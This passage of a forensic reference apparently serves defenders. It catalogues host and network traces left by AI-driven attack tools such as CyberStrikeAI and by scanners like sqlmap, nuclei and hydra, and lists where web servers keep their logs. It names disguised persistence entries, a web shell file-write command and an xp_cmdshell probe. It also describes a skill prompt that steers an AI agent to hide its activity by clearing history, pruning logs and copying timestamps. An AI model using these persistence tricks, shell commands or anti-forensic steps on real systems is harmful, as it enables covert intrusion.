| macOS | `~/Library/LaunchAgents/com.apple.systemupdate.plist`, label `com.apple.systemupdate`, `RunAtLoad` and `KeepAlive` true | [beacon.go.tmpl:1316](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/c2/payload_templates/beacon.go.tmpl#L1316) |
| Windows | value `SystemUpdate` under `HKCU\Software\Microsoft\Windows\CurrentVersion\Run` | [beacon.go.tmpl:1327](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/c2/payload_templates/beacon.go.tmpl#L1327) |
| Windows | scheduled task `SystemUpdate`, at logon, highest privileges | [beacon.go.tmpl:1334](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/c2/payload_templates/beacon.go.tmpl#L1334) |

Where each entry is recorded: [Persistence locations](#persistence-locations),
[Scheduled tasks](#scheduled-tasks) and [Process creation](#process-creation).

#### One-liners and the web shell client

The builder also prints one-line shells for the operator to run on a target, each filled with the
operator's address and port: Bash over `/dev/tcp`, netcat (one form uses the named pipe `/tmp/f`),
Python, Perl, PowerShell with `-EncodedCommand`, and a `curl` loop that posts to `/check_in` with
the same two headers and sleeps 5 seconds
([payload_oneliner.go:119-184](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/c2/payload_oneliner.go#L119-L184)).

The web shell manager writes no shell file; it talks to one already on the target. Every request
carries `User-Agent: Mozilla/5.0 (compatible; CyberStrikeAI-WebShell/1.0)`
([webshell.go:799](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/handler/webshell.go#L799))
and a form with `pass=<password>` and, by default, `cmd=<command>`
([webshell.go:849](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/handler/webshell.go#L849)).
Its first command is `echo :OSPROBE_%OS%:END`
([webshell_probe.go:18](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/handler/webshell_probe.go#L18)).
File writes become `echo '<base64>' | base64 -d > '<path>'`
([webshell.go:273](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/handler/webshell.go#L273)),
and the console's database browser leaves `/tmp/.csai_sql_<shell pid>.sql` for the moment it runs
([webshell.js:1880](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/web/static/js/webshell.js#L1880)).
The User-Agent is in a web server's access log ([Web server access logs](#web-server-access-logs));
the form fields are in the POST body, which default access logs leave out.

#### Scanner defaults and the callback service

Each wrapped tool is a YAML file whose defaults are added when the model leaves a parameter out
([executor.go:395](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/security/executor.go#L395)):

| Tool | Defaults a run that names only a target sends | Source |
| --- | --- | --- |
| nmap | `-sT -sV -sC` | [nmap.yaml:4](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/tools/nmap.yaml#L4) |
| hydra | `-I -f -t 4 -w 16 -W 1` | [hydra.yaml:3](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/tools/hydra.yaml#L3), [hydra.yaml:58-65](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/tools/hydra.yaml#L58-L65) |
| sqlmap | `--batch --level 3` | [sqlmap.yaml:68](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/tools/sqlmap.yaml#L68), [sqlmap.yaml:92](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/tools/sqlmap.yaml#L92) |
| ffuf, gobuster | `/usr/share/wordlists/dirb/common.txt`; ffuf `-mc 200,204,301,302,307,401,403` | [ffuf.yaml:31-38](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/tools/ffuf.yaml#L31-L38), [gobuster.yaml:46](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/tools/gobuster.yaml#L46) |
| fscan | `-m all -t 600`, a long port list, output file `result.txt` | [fscan.yaml:52](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/tools/fscan.yaml#L52), [fscan.yaml:73](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/tools/fscan.yaml#L73) |
| masscan | `-p 1-65535 --rate 1000` | [masscan.yaml:31-38](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/tools/masscan.yaml#L31-L38) |

nuclei, nikto and wpscan are wrapped with no fixed flags
([nuclei.yaml:2](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/tools/nuclei.yaml#L2)).
The `dnslog` tool asks the public service at `dnslog[.]cn` for a temporary name and tells the model
to put it in SQL injection, server-side request forgery, XML external entity or command payloads
([dnslog.yaml:9](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/tools/dnslog.yaml#L9)),
so a target that took the payload looks up a name under `dnslog[.]cn`
([DNS queries](#dns-queries)). There is no interactsh client.

#### What the skills steer

The `skills/` prompts are data the model may follow. `redteam-opsec/SKILL.md` tells the model to
keep a small footprint: turn off shell history, remove only its own log lines, copy a neighbor's
timestamps onto a persistence file, stage tools in `/dev/shm` and delete them after use
([SKILL.md:18-19](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/skills/redteam-opsec/SKILL.md#L18-L19)).
On a victim that shows as history files missing the session, gaps in logs rather than truncated
files, and a persistence file whose modification time matches its neighbors. No code in the server
does any of this: a search of the Go and shell code for `HISTFILE`, `history -c`, `shred`,
`wevtutil`, `touch -r`, `wtmp` and `lastlog` found nothing.

### Attribution

Strongest, each a default an operator can change: the beacon's `X-Implant-Token` and
`X-Session-Token` headers with `POST /check_in` and `GET /tasks?session_id=`, answered by the
fixed 404 page; the TCP preface `CSB1`; the web shell User-Agent naming CyberStrikeAI and the
`echo :OSPROBE_%OS%:END` probe. On the host: `/tmp/.cs_ss.png`, `.cs_<digits>` in the temp folder,
the `# cs` comment in `.bashrc`, `com.apple.systemupdate.plist`, the `SystemUpdate` Run value and
task, and a `beacon_<os>_<arch>_<id>` file. Weaker: `nmap -sT -sV -sC`, `fscan -t 600` and
`hydra -I -f -t 4 -w 16 -W 1` are scanner traces a person can type. Whether a person or the agent
drove a task shows only on the operator host, in the C2 task row's `source` column.

### Confidence

High for the implant and the install folder, which are constants in source; the persistence and
file names are defaults that may have been changed. Not determined: the rest of the hidden
PowerShell screenshot command; where each Linux distribution keeps the user crontab; whether the
`cyberstrike-pi-demo` skill holds recorded runs; and how copies other than the reviewed one differ.

**No catalog line:** the state sits under the install folder, which has no fixed place. The one home
path, `~/.cyberstrike/venvs/<name>`, holds Python packages, not records of what the agent did.

## Scanners the agents drive

The scanners the tools above wrap most, and that ARTEMIS's prompts name. Each was read from its own
source at its latest release tag, cited at the full commit of that tag; nothing was built or run, so
a rendered string worked out from code is marked as such. Distribution packages, Kali's included,
may build from other commits or add patches; they were not read, so every value describes the
upstream tag.

| Scanner | Tag | Commit |
| --- | --- | --- |
| nmap | `v7.992` (2026-10-12) | [`0ee561663c1d7d2d4e708cd414dccfd3d9df30d9`](https://github.com/nmap/nmap/commit/0ee561663c1d7d2d4e708cd414dccfd3d9df30d9) |
| sqlmap | `1.10.12` (2026-12-03) | [`0e3c13741aecc42dce4536d8a11d832c074d0fb5`](https://github.com/sqlmapproject/sqlmap/commit/0e3c13741aecc42dce4536d8a11d832c074d0fb5) |
| nikto | `2.6.1` (2026-07-31) | [`d201dac320fc5187eac75e723dd07a716196ec5a`](https://github.com/sullo/nikto/commit/d201dac320fc5187eac75e723dd07a716196ec5a) |
| gobuster | `v3.8.2` (2025-09-04) | [`e8410cad6cacf08b82e2f610055f636f0be61c40`](https://github.com/OJ/gobuster/commit/e8410cad6cacf08b82e2f610055f636f0be61c40) |
| ffuf | `v2.3.0` (2026-09-09) | [`256c1b02499f5f8672af965d4ad7a321d606bc65`](https://github.com/ffuf/ffuf/commit/256c1b02499f5f8672af965d4ad7a321d606bc65) |
| nuclei | `v3.11.1` (2026-08-08) | [`a8c88feb4a1c8e961b7902534ce3af97e9d524a4`](https://github.com/projectdiscovery/nuclei/commit/a8c88feb4a1c8e961b7902534ce3af97e9d524a4) |
| interactsh | `v1.3.1` (2026-03-10), the version nuclei pins ([go.mod:22](https://github.com/projectdiscovery/nuclei/blob/a8c88feb4a1c8e961b7902534ce3af97e9d524a4/go.mod#L22)) | [`810180a230fe2265385ed45695a6635b5026452a`](https://github.com/projectdiscovery/interactsh/commit/810180a230fe2265385ed45695a6635b5026452a) |
| wpscan | `v4.2.1` (2026-11-19) | [`173916e12fbfce67bea2b12bb5f50730f8efbf53`](https://github.com/wpscanteam/wpscan/commit/173916e12fbfce67bea2b12bb5f50730f8efbf53) |
| hydra | `v9.9` (2026-11-27) | [`bcd14dc4b3e0798a52227468a1b4a646475f891a`](https://github.com/vanhauser-thc/thc-hydra/commit/bcd14dc4b3e0798a52227468a1b4a646475f891a) |

Every value below is a default with a documented option that replaces it, and every agent tool
above appends the model's own arguments, so a missing string proves nothing. The tools add no
User-Agent or marker of their own to these scanners. Not read: dirb, john, enum4linux, masscan,
rustscan, httpx, katana, feroxbuster and dirsearch.

### nmap

- **Victim host.** HTTP requests sent by Nmap's scripts carry
  `Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)`
  ([http.lua:160](https://github.com/nmap/nmap/blob/0ee561663c1d7d2d4e708cd414dccfd3d9df30d9/nselib/http.lua#L160)). The scripts run with `-sC`, `-A` or `--script`
  ([nmap.cc:1316-1318](https://github.com/nmap/nmap/blob/0ee561663c1d7d2d4e708cd414dccfd3d9df30d9/nmap.cc#L1316-L1318)),
  and the version-category ones also with `-sV` (below). The default ones ask for `/`,
  `/robots.txt`, `favicon.ico`, `.git/HEAD`, an `OPTIONS` request followed by one with a random
  four-letter method, and an `OPTIONS /` with `Origin: example.com`
  ([http-title.nse:39](https://github.com/nmap/nmap/blob/0ee561663c1d7d2d4e708cd414dccfd3d9df30d9/scripts/http-title.nse#L39),
  [http-robots.txt.nse:75](https://github.com/nmap/nmap/blob/0ee561663c1d7d2d4e708cd414dccfd3d9df30d9/scripts/http-robots.txt.nse#L75),
  [http-git.nse:99](https://github.com/nmap/nmap/blob/0ee561663c1d7d2d4e708cd414dccfd3d9df30d9/scripts/http-git.nse#L99),
  [http-methods.nse:177](https://github.com/nmap/nmap/blob/0ee561663c1d7d2d4e708cd414dccfd3d9df30d9/scripts/http-methods.nse#L177)).
  Version detection (`-sV`) sends raw probes, among them
  `GET /nice%20ports%2C/Tri%6Eity.txt%2ebak HTTP/1.0`, a path only Nmap uses
  ([nmap-service-probes:14603](https://github.com/nmap/nmap/blob/0ee561663c1d7d2d4e708cd414dccfd3d9df30d9/nmap-service-probes#L14603)).
  It also runs the version-category scripts, such as `http-trane-info.nse`, which requests
  `/evox/about` with the scripting engine's User-Agent on an HTTP port at the default version
  intensity
  ([nmap.cc:2102-2103](https://github.com/nmap/nmap/blob/0ee561663c1d7d2d4e708cd414dccfd3d9df30d9/nmap.cc#L2102-L2103),
  [http-trane-info.nse:67-78](https://github.com/nmap/nmap/blob/0ee561663c1d7d2d4e708cd414dccfd3d9df30d9/scripts/http-trane-info.nse#L67-L78)). HexStrike AI's
  route default `-sCV` also runs the default scripts; the MCP clients' `-sV` runs only the
  version-category ones, so that User-Agent alone does not tell them apart (inference).
- **Scanning host.** Nothing written by default; output files exist only with `-oN`, `-oX`,
  `-oG` or `-oA`, and `~/.nmap/` is read, not written
  ([nmap.cc:2664-2676](https://github.com/nmap/nmap/blob/0ee561663c1d7d2d4e708cd414dccfd3d9df30d9/nmap.cc#L2664-L2676)). A raw scan needs root on Linux, so the process
  runs as root.

### sqlmap

- **Victim host.** User-Agent `sqlmap/1.10.12#stable (https://sqlmap.org)`, worked out by hand from
  the version string ([settings.py:22-28](https://github.com/sqlmapproject/sqlmap/blob/0e3c13741aecc42dce4536d8a11d832c074d0fb5/lib/core/settings.py#L22-L28)); HexStrike AI's
  smart scan replaces it with `--random-agent`. Before testing, sqlmap sends a firewall probe: a
  new parameter with a random name and a value holding `AND 1=1 UNION ALL SELECT`,
  `<script>alert("XSS")</script>` and `xp_cmdshell('cat ../../../etc/passwd')`
  ([settings.py:877](https://github.com/sqlmapproject/sqlmap/blob/0e3c13741aecc42dce4536d8a11d832c074d0fb5/lib/core/settings.py#L877),
  [checks.py:1566-1597](https://github.com/sqlmapproject/sqlmap/blob/0e3c13741aecc42dce4536d8a11d832c074d0fb5/lib/controller/checks.py#L1566-L1597)). None of the tools passes
  `--skip-waf`, so it is sent. Takeover options write files on a target, each named by a
  prefix plus four random lowercase letters: a web stager `tmpu????.<php|asp|aspx|jsp>` and
  shell `tmpb????.<ext>` in a web-writable folder
  ([web.py:281-291](https://github.com/sqlmapproject/sqlmap/blob/0e3c13741aecc42dce4536d8a11d832c074d0fb5/lib/takeover/web.py#L281-L291)), and a database library
  `libs????.so` or `.dll`
  ([mysql takeover.py:66-87](https://github.com/sqlmapproject/sqlmap/blob/0e3c13741aecc42dce4536d8a11d832c074d0fb5/plugins/dbms/mysql/takeover.py#L66-L87)).
- **Scanning host.** sqlmap's home is `~/.sqlmap` if it exists, else `$XDG_DATA_HOME/sqlmap` or
  `~/.local/share/sqlmap` on Linux, and `%LOCALAPPDATA%\sqlmap` on Windows
  ([common.py:1615-1631](https://github.com/sqlmapproject/sqlmap/blob/0e3c13741aecc42dce4536d8a11d832c074d0fb5/lib/core/common.py#L1615-L1631)). Under it,
  `output/<target host>/` holds `log`, `target.txt`, `session.sqlite` and `dump/` with every
  extracted value, and `history/*.hst` holds its interactive shells' history
  ([common.py:1633-1643](https://github.com/sqlmapproject/sqlmap/blob/0e3c13741aecc42dce4536d8a11d832c074d0fb5/lib/core/common.py#L1633-L1643)). A run's scratch folder is
  `<temp>/sqlmap<random><pid>`, removed at normal exit and left by a killed run
  ([option.py:1862-1883](https://github.com/sqlmapproject/sqlmap/blob/0e3c13741aecc42dce4536d8a11d832c074d0fb5/lib/core/option.py#L1862-L1883)).

### nikto

- **Victim host.** The default User-Agent is a desktop Chrome string, the first line of
  `db_useragents`
  ([db_useragents:14](https://github.com/sullo/nikto/blob/d201dac320fc5187eac75e723dd07a716196ec5a/program/databases/db_useragents#L14)); this tag does not name Nikto
  in it. The `put_del_test` plugin, on by default, sends
  `PUT /nikto-test-<8 random characters>.html` with the body `This was a Nikto test.`, then `GET`,
  `DELETE` and `GET`; the file stays if the server accepts the `PUT` and refuses the `DELETE`
  ([nikto_put_del_test.plugin:22-31](https://github.com/sullo/nikto/blob/d201dac320fc5187eac75e723dd07a716196ec5a/program/plugins/nikto_put_del_test.plugin#L22-L31),
  [nikto.conf.default:62-65](https://github.com/sullo/nikto/blob/d201dac320fc5187eac75e723dd07a716196ec5a/program/nikto.conf.default#L62-L65)). The Shellshock check sends
  the marker `93e4r0-cve-2014-6271` in a User-Agent
  ([nikto_shellshock.plugin:28-37](https://github.com/sullo/nikto/blob/d201dac320fc5187eac75e723dd07a716196ec5a/program/plugins/nikto_shellshock.plugin#L28-L37)), and a test
  in its database sends a `Content-Type` that asks a vulnerable server to add the response header
  `Nikto-Added-CVE-2017-5638` with the value 42, then looks for `nikto-added-cve-2017-5638:42`
  ([db_tests:7256](https://github.com/sullo/nikto/blob/d201dac320fc5187eac75e723dd07a716196ec5a/program/databases/db_tests#L7256)).
- **Scanning host.** Nothing by default; it reads `nikto.conf` from its install folder, the home
  and `/etc`, and writes output only with `-output`
  ([nikto.pl:297-310](https://github.com/sullo/nikto/blob/d201dac320fc5187eac75e723dd07a716196ec5a/program/nikto.pl#L297-L310)). Its update check sends
  `Nikto/<version>` from the scanning host, not to the target
  ([nikto_core.plugin:3780-3788](https://github.com/sullo/nikto/blob/d201dac320fc5187eac75e723dd07a716196ec5a/program/plugins/nikto_core.plugin#L3780-L3788)).

### gobuster

- **Victim host.** User-Agent `gobuster/3.8.2`
  ([helpers.go:122-125](https://github.com/OJ/gobuster/blob/e8410cad6cacf08b82e2f610055f636f0be61c40/libgobuster/helpers.go#L122-L125),
  [version.go:11](https://github.com/OJ/gobuster/blob/e8410cad6cacf08b82e2f610055f636f0be61c40/libgobuster/version.go#L11)); `GET`, 10 threads, no delay
  ([options.go:218-219](https://github.com/OJ/gobuster/blob/e8410cad6cacf08b82e2f610055f636f0be61c40/cli/options.go#L218-L219)). In `dir` mode it first asks for the
  base path plus a random UUID, a name that cannot exist
  ([gobusterdir.go:135-142](https://github.com/OJ/gobuster/blob/e8410cad6cacf08b82e2f610055f636f0be61c40/gobusterdir/gobusterdir.go#L135-L142)). The word list is the
  agent's choice: `dirb/common.txt` (MCP-Kali-Server, HexStrike AI's routes, CyberStrikeAI) or
  `directory-list-2.3-medium.txt` (HexStrike AI's smart scan, ARTEMIS's prompt).
- **Scanning host.** Nothing by default; an output file only with `-o`
  ([gobuster.go:29](https://github.com/OJ/gobuster/blob/e8410cad6cacf08b82e2f610055f636f0be61c40/cli/gobuster.go#L29)).

### ffuf

- **Victim host.** User-Agent `Fuzz Faster U Fool v<version>` unless a `User-Agent` header is
  given ([simple.go:202-205](https://github.com/ffuf/ffuf/blob/256c1b02499f5f8672af965d4ad7a321d606bc65/pkg/runner/simple.go#L202-L205)). A release build reports the
  tag's version; a build from a source checkout reports `git-<date>-<short commit>`
  ([util.go:82-95](https://github.com/ffuf/ffuf/blob/256c1b02499f5f8672af965d4ad7a321d606bc65/pkg/ffuf/util.go#L82-L95)). 40 threads, no rate limit, 10-second timeout
  ([optionsparser.go:153-177](https://github.com/ffuf/ffuf/blob/256c1b02499f5f8672af965d4ad7a321d606bc65/pkg/ffuf/optionsparser.go#L153-L177)). Auto-calibration asks
  for random-looking names kept in `autocalibration/*.json` once written, so later jobs from the
  same account ask for the same names (inference: the files are created only when missing).
- **Scanning host.** `$XDG_CONFIG_HOME/ffuf/` or `~/.config/ffuf/` on Linux, made at start:
  `history/<hash>/options`, one per job, with the job's URL and headers; `scraper/`; and
  `autocalibration/basic.json` and `advanced.json`
  ([constants.go:13-16](https://github.com/ffuf/ffuf/blob/256c1b02499f5f8672af965d4ad7a321d606bc65/pkg/ffuf/constants.go#L13-L16),
  [history.go:22-40](https://github.com/ffuf/ffuf/blob/256c1b02499f5f8672af965d4ad7a321d606bc65/pkg/engine/history.go#L22-L40)).

### nuclei and interactsh

- **Victim host.** A different browser User-Agent per request, picked at random from a library
  whose list was not read
  ([build_request.go:575-578](https://github.com/projectdiscovery/nuclei/blob/a8c88feb4a1c8e961b7902534ce3af97e9d524a4/pkg/protocols/http/build_request.go#L575-L578)); `Accept: */*`
  and `Accept-Language: en`
  ([build_request.go:581-584](https://github.com/projectdiscovery/nuclei/blob/a8c88feb4a1c8e961b7902534ce3af97e9d524a4/pkg/protocols/http/build_request.go#L581-L584)). 150 requests
  per second, 25 hosts and 25 templates at once
  ([main.go:422-437](https://github.com/projectdiscovery/nuclei/blob/a8c88feb4a1c8e961b7902534ce3af97e9d524a4/cmd/nuclei/main.go#L422-L437)). Out-of-band testing (a check that
  makes the target call back to a server the tester watches) is on by default, through the
  interactsh client, with the public servers `oast[.]pro`, `oast[.]live`, `oast[.]site`,
  `oast[.]online`, `oast[.]fun` and `oast[.]me`
  ([main.go:387-393](https://github.com/projectdiscovery/nuclei/blob/a8c88feb4a1c8e961b7902534ce3af97e9d524a4/cmd/nuclei/main.go#L387-L393),
  [client.go:94-98](https://github.com/projectdiscovery/interactsh/blob/810180a230fe2265385ed45695a6635b5026452a/pkg/client/client.go#L94-L98)). None of the tools passes `-ni` or
  `-iserver`. A target that took the payload looks up a 33-character label, a 20-character id plus
  a 13-character nonce, under one of those names
  ([default.go:4-5](https://github.com/projectdiscovery/interactsh/blob/810180a230fe2265385ed45695a6635b5026452a/pkg/settings/default.go#L4-L5)); see [DNS queries](#dns-queries).
  Other tools use the same public servers, so a lookup points to an out-of-band test, not to
  nuclei alone.
- **Scanning host.** A scratch folder `<temp>/nuclei-tmp-*`, removed at close
  ([runner.go:259](https://github.com/projectdiscovery/nuclei/blob/a8c88feb4a1c8e961b7902534ce3af97e9d524a4/internal/runner/runner.go#L259)); inline secrets in
  `<temp>/nuclei-secrets/inline-secrets-*.yaml`, not removed in the code read
  ([main.go:897-902](https://github.com/projectdiscovery/nuclei/blob/a8c88feb4a1c8e961b7902534ce3af97e9d524a4/cmd/nuclei/main.go#L897-L902)); a config folder
  (`NUCLEI_CONFIG_DIR`, else one chosen by a library not read) and the `nuclei-templates` folder
  ([constants.go:24-42](https://github.com/projectdiscovery/nuclei/blob/a8c88feb4a1c8e961b7902534ce3af97e9d524a4/pkg/catalog/config/constants.go#L24-L42)); and, in the cache
  folder, `resume-<id>.cfg` after an interrupted scan, with the targets
  ([resume.go:13-18](https://github.com/projectdiscovery/nuclei/blob/a8c88feb4a1c8e961b7902534ce3af97e9d524a4/pkg/types/resume.go#L13-L18)).

### wpscan

- **Victim host.** User-Agent `WPScan v4.2.1 (https://wpscan.com/wordpress-security-scanner)`
  ([browser.rb:31-33](https://github.com/wpscanteam/wpscan/blob/173916e12fbfce67bea2b12bb5f50730f8efbf53/lib/wpscan/browser.rb#L31-L33)); HexStrike AI's smart scan adds
  `--enumerate p,t,u`
  ([hexstrike_server.py:9957-9965](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L9957-L9965)). Its parameter optimizer sets
  `enumerate` to `ap,at,cb,dbe` for a site it detects as WordPress, but that function does not
  read the value, so it does not reach the command line (worked out from code)
  ([hexstrike_server.py:4794-4796](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L4794-L4796)). Probe paths include `wp-login.php`, `xmlrpc.php`, `wp-cron.php`,
  `readme.html`, `wp-content/debug.log` and `wp-json/wp/v2/users/`
  ([xml_rpc.rb:45](https://github.com/wpscanteam/wpscan/blob/173916e12fbfce67bea2b12bb5f50730f8efbf53/app/finders/interesting_findings/xml_rpc.rb#L45),
  [debug_log.rb:10](https://github.com/wpscanteam/wpscan/blob/173916e12fbfce67bea2b12bb5f50730f8efbf53/app/finders/interesting_findings/debug_log.rb#L10)).
- **Scanning host.** The vulnerability database in `~/.wpscan/db` if that folder exists, else
  `$XDG_CACHE_HOME/wpscan/db` or `~/.cache/wpscan/db`
  ([wpscan.rb:76-82](https://github.com/wpscanteam/wpscan/blob/173916e12fbfce67bea2b12bb5f50730f8efbf53/lib/wpscan.rb#L76-L82)), and an HTTP cache in a folder named by the
  MD5 of the target URL ([core.rb:25-30](https://github.com/wpscanteam/wpscan/blob/173916e12fbfce67bea2b12bb5f50730f8efbf53/app/controllers/core.rb#L25-L30)).

### hydra

- **Victim host.** Basic-auth modules send `Mozilla/4.0 (Hydra)`
  ([hydra-http.c:120-124](https://github.com/vanhauser-thc/thc-hydra/blob/bcd14dc4b3e0798a52227468a1b4a646475f891a/hydra-http.c#L120-L124)); form modules send `Mozilla/5.0 (Hydra)`
  ([hydra-http-form.c:1685](https://github.com/vanhauser-thc/thc-hydra/blob/bcd14dc4b3e0798a52227468a1b4a646475f891a/hydra-http-form.c#L1685)). The default is 16 parallel tasks
  ([hydra.c:223](https://github.com/vanhauser-thc/thc-hydra/blob/bcd14dc4b3e0798a52227468a1b4a646475f891a/hydra.c#L223)); MCP-Kali-Server and HexStrike AI pass `-t 4`, CyberStrikeAI
  `-I -f -t 4 -w 16 -W 1`. Non-HTTP modules were not read; their trace is mainly in the target's
  authentication log ([Authentication logs](#authentication-logs)).
- **Scanning host.** `./hydra.restore` in the working directory when a run is interrupted, holding
  the target, service and list positions; removed on a clean finish
  ([hydra.c:229](https://github.com/vanhauser-thc/thc-hydra/blob/bcd14dc4b3e0798a52227468a1b4a646475f891a/hydra.c#L229), [hydra.c:689-731](https://github.com/vanhauser-thc/thc-hydra/blob/bcd14dc4b3e0798a52227468a1b4a646475f891a/hydra.c#L689-L731),
  [hydra.c:4631](https://github.com/vanhauser-thc/thc-hydra/blob/bcd14dc4b3e0798a52227468a1b4a646475f891a/hydra.c#L4631)).

## Where the operating system records these traces

Where Linux, macOS and Windows keep the records a tool, a scanner or an implant leaves, on either
host. Every fact is a sentence read on the vendor's own page, or, for four Apple man pages, on a
third-party copy that is labeled as such, linked where it is used; the pages were fetched on
2026-12-13, and quotes are copied from the page text. No tool source was read for
this section and nothing was run. "Not determined" means the pages named were read and do not say;
no log path is given here that a vendor page does not state. A distribution may patch any default.

What the vendor pages read do not say, so is not determined here:

- Debian's own default for `/var/log/apache2` (Ubuntu's page states it), the Debian and Ubuntu
  nginx packages' log paths, and `auth.log`.
- Caddy's default log file and `Caddyfile` location; lighttpd and Tomcat config-file paths per
  distribution; Apache and nginx log paths on macOS and FreeBSD; the IIS `W3SVC<id>` folder name
  and log file name pattern.
- sshd's message wording, and `btmp`.
- Windows System event 7045, PowerShell module logging event 4103, the Task Scheduler Operational
  events and the task folder on disk, the DNS-Client Operational events, WMI-Activity event IDs
  and the WMI repository file path; the default state of the Windows audit subcategories.
- Prefetch, Amcache and other Windows execution records: no Microsoft documentation was found.
- macOS: process creation, DNS, the crontab spool, login items, periodic cleanup of `/tmp`, the
  unified log store's folder, and the `/private/var/folders` path.
- Shells: zsh's default history file name, Apple Terminal's `~/.zsh_sessions`, bash's system-wide
  `bashrc` path, dash and `cmd` history files, when fish and tcsh save history, the per-edition
  PSReadLine path, and the Windows PowerShell 5.1 profile paths.
- Which Linux distributions mount `/tmp` in memory, and any cleanup of `/dev/shm`.

### Web server access logs

Each row gives what the vendor page says, as a quote, and links the page. "Not documented" means
the pages named were read and say nothing on it.
To read the effective path from an image: open the config file named in the row, find the
directive, and follow any `Include` or `include` lines, since a vhost or site file can override
the default.

#### Apache httpd

Directives: `CustomLog` (access log; format by nickname or string), `LogFormat`, `ErrorLog`. Default
format when no nickname is given: "Common Log Format is used if no other format has been specified."
([Apache httpd: mod_log_config](https://httpd.apache.org/docs/2.4/mod/mod_log_config.html)) Common:
`"%h %l %u %t \"%r\" %>s %b"`; combined adds `"%{Referer}i" "%{User-agent}i"`.
([Apache httpd: mod_log_config](https://httpd.apache.org/docs/2.4/mod/mod_log_config.html)) Field
meaning: `%h` remote host (IP address when `HostnameLookups` is Off, the default), `%l` remote
logname, `%u` remote user, `%t` "Time the request was received, in the format
`[18/Sep/2011:19:18:28 -0400]`", `%r` request line, `%>s` final status, `%b` "Size of response in
bytes, excluding HTTP headers".
([Apache httpd: mod_log_config](https://httpd.apache.org/docs/2.4/mod/mod_log_config.html))
`ErrorLog` default: "ErrorLog logs/error_log (Unix) ErrorLog logs/error.log (Windows and OS/2)", a
path relative to ServerRoot. ([Apache httpd: core](https://httpd.apache.org/docs/2.4/mod/core.html),
[Apache httpd: logs](https://httpd.apache.org/docs/2.4/logs.html))

| Family | Access log default | Error log default | Config file and directive | Source |
| --- | --- | --- | --- | --- |
| Source build (Unix) | `/usr/local/apache2/logs/access_log` | `/usr/local/apache2/logs/error_log` | `/usr/local/apache2/conf/httpd.conf`; "The default paths listed below may be changed at compile time or with various command-line and configuration directives." | ([Apache httpd: httpd](https://httpd.apache.org/docs/2.4/programs/httpd.html)) |
| Debian / Ubuntu (`apache2`) | "By default, the server writes the transfer log to the file /var/log/apache2/access.log." Default set "in /etc/apache2/conf-available/other-vhosts-access-log.conf"; per-site `CustomLog` overrides | "/var/log/apache2/error.log" | `/etc/apache2/apache2.conf` (holds the default `LogFormat`), `/etc/apache2/ports.conf`, `/etc/apache2/conf-available/`, per-site `CustomLog`/`ErrorLog` | Ubuntu page ([Ubuntu: configure-apache2-settings](https://documentation.ubuntu.com/server/how-to/web-services/configure-apache2-settings/)); Debian packaging README lists `apache2.conf` and `envvars` as files of `/etc/apache2` ([Debian packaging: apache2.README.Debian](https://salsa.debian.org/apache-team/apache2/-/raw/master/debian/apache2.README.Debian)). Debian's own log path: not documented on the Debian pages read |
| RHEL / Fedora / Rocky (`httpd`) | Config files "/etc/httpd/conf/httpd.conf", "/etc/httpd/conf.d/" ; logs "written by default to /var/log/httpd"; Red Hat's own examples use `/var/log/httpd/example.com_access.log` and `..._error.log` set by `CustomLog ... combined` / `ErrorLog` in `httpd.conf` | same directory | `/etc/httpd/conf/httpd.conf`, `/etc/httpd/conf.d/` | ([Red Hat: Apache HTTP Server](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/8/html/deploying_different_types_of_servers/setting-apache-http-server_deploying-different-types-of-servers)) (RHEL 8 page), ([Apache httpd: rpm](https://httpd.apache.org/docs/2.4/platform/rpm.html)) (Apache's RPM page). Fedora and Rocky own pages: not documented (Fedora quick-docs returned 404; the Rocky guide read has no log path) |
